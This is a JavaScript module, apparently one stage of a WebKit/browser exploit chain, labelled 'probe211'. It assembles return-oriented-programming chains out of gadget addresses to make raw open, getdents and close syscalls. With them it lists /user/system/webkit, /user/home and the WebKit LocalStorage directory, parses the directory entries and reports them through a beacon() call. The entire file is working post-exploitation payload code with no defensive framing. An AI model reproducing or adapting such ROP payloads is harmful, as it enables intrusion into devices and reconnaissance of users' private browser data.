// probe211 — inventory /user/system/webkit and /user/home.
//
//   round 0: list /user/system/webkit
//   round 1: list /user/home
//   round 2: list /user/system/webkit/LocalStorage
const p211_SYS_OPEN = 5;
const p211_SYS_CLOSE = 6;
const p211_SYS_GETDENTS = 0x110;
const p211_O_RDONLY = 0;
const p211_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

const p211_DIRS = ['/user/system/webkit', '/user/home', '/user/system/webkit/LocalStorage'];

let p211_abuf = 0;
let p211_fd = 0;
let p211_dbuf = [];
let p211_count = [];

function p211_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p211_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p211_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p211_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p211_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p211_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p211_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p211_abuf = malloc(0x100);
  p211_fd = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p211_abuf + i, 0);
  write64(p211_fd, 0);
  for (let i = 0; i < p211_DIRS.length; i++) {
    p211_dbuf.push(malloc(0x2000));
    p211_count.push(malloc(8));
    for (let j = 0; j < 0x2000; j++) write8(p211_dbuf[i] + j, 0);
    write64(p211_count[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const plan = [p211_write_string_raw(T, p211_abuf, p211_DIRS[round])];
  const open_raw = p211_call(T, p211_SYS_OPEN, [p211_abuf, p211_O_RDONLY | p211_O_DIRECTORY]);
  open_raw.push(T.pop_rdi, p211_fd, T.store_rax);
  plan.push({ raw: open_raw, tag: 'open_dir' });
  plan.push({ raw: p211_fd_call(T, p211_SYS_GETDENTS, [T.pop_rsi, p211_dbuf[round], T.pop_rdx, 0x2000]), tag: 'getdents' });
  plan.push({ raw: [T.pop_rdi, p211_count[round], T.store_rax], tag: 'save_count' });
  plan.push({ raw: p211_fd_call(T, p211_SYS_CLOSE, []), tag: 'close_dir' });
  return plan;
}

function p211_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 80) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 3;
}

function poc_finish() {
  let text = '';
  for (let i = 0; i < p211_DIRS.length; i++) {
    const c = p211_u32(p211_count[i]);
    text += `|d${i}=${p211_DIRS[i]}:${c}:${p211_parse(p211_dbuf[i], c)}`;
  }
  beacon('P211', text);
}
